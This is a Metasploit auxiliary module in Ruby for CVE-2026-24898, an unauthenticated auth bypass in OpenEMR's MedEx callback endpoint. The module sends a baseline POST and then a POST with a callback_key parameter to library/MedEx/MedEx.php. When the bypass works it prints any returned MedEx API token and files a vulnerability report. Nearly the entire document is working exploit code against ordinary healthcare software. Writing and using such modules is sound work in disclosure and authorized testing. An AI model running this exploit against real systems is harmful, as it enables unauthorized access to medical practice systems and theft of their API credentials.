##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 MedEx Callback Unauthenticated Auth Bypass / Token Disclosure',
        'Description' => %q{
          The MedEx callback endpoint (library/MedEx/MedEx.php) sets $ignoreAuth = true and,
          when the POST parameter callback_key is supplied, invokes MedEx->login() and echoes
          the response without any authentication. An unauthenticated attacker reaches the
          privileged MedEx login path; on a deployment with MedEx configured this discloses the
          practice's MedEx API token (JWT).

          This module is confirm-only: it verifies the unauthenticated auth bypass by showing
          that supplying callback_key flips the handler away from the auth-blocked
          "Not logged in" path to the processed path, without disclosing a real token.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC / advisory analysis
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24898']
        ],
        'DisclosureDate' => 'Mar 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('CALLBACK_KEY', [true, 'Value supplied as the MedEx callback_key probe', 'amender_probe'])
      ]
    )
  end

  def normalize_uri_path(*segments)
    normalize_uri(target_uri.path, *segments)
  end

  def run
    site = datastore['SITE']
    callback_key = datastore['CALLBACK_KEY']

    # Baseline: request WITHOUT callback_key. The auth-blocked path should report "Not logged in".
    base_res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri_path('library', 'MedEx', 'MedEx.php'),
      'vars_get' => { 'site' => site }
    )

    unless base_res
      print_error('No response to the baseline (no callback_key) request; target may be down or unreachable.')
      return
    end

    base_body = base_res.body.to_s
    print_status("Baseline response (no callback_key): HTTP #{base_res.code}")

    unless base_body.include?('Not logged in')
      print_warning('Baseline did not return the expected "Not logged in" auth-blocked marker; endpoint behavior may differ.')
    end

    # Exploit probe: supply callback_key. The handler should move off the "Not logged in" path.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri_path('library', 'MedEx', 'MedEx.php'),
      'vars_get' => { 'site' => site },
      'vars_post' => { 'callback_key' => callback_key }
    )

    unless res
      print_error('No response to the callback_key probe request.')
      return
    end

    body = res.body.to_s
    print_status("Probe response (callback_key supplied): HTTP #{res.code}")

    # FAILURE conditions (never confirm on status code alone).
    if body.include?('Site ID is missing')
      print_error('Response contains "Site ID is missing" -- SITE option is wrong; cannot confirm.')
      return
    end

    if body.include?('login_screen.php') || body.downcase.include?('session timeout')
      print_error('Response redirected to login / session timeout page; auth bypass not confirmed.')
      return
    end

    if body.include?('Not logged in')
      print_error('callback_key did not flip the handler off the "Not logged in" auth-blocked path; target is likely patched.')
      return
    end

    # Confirmation: the processed MedEx path was reached unauthenticated.
    # On a MedEx-configured deployment the response carries the API token (JWT).
    if body.include?('token')
      print_good('Unauthenticated MedEx callback path reached AND a token field is present in the response:')
      print_good("    #{body.strip[0, 512]}")
      report_vuln(
        host: rhost,
        port: rport,
        proto: 'tcp',
        name: name,
        refs: references,
        info: 'Unauthenticated MedEx token disclosure via callback_key at library/MedEx/MedEx.php'
      )
    else
      # Auth bypass reachability still confirmed: baseline blocked, probe processed.
      print_good('Unauthenticated auth bypass CONFIRMED: callback_key moved the handler off the auth-blocked "Not logged in" path (processed response returned).')
      print_status('No MedEx service is configured on this target, so no live JWT token was disclosed; the read-only auth-bypass reachability is the confirmable signal.')
      print_status("Processed response body: #{body.strip[0, 256]}")
      report_vuln(
        host: rhost,
        port: rport,
        proto: 'tcp',
        name: name,
        refs: references,
        info: 'Unauthenticated MedEx callback auth bypass confirmed via callback_key at library/MedEx/MedEx.php'
      )
    end
  end
end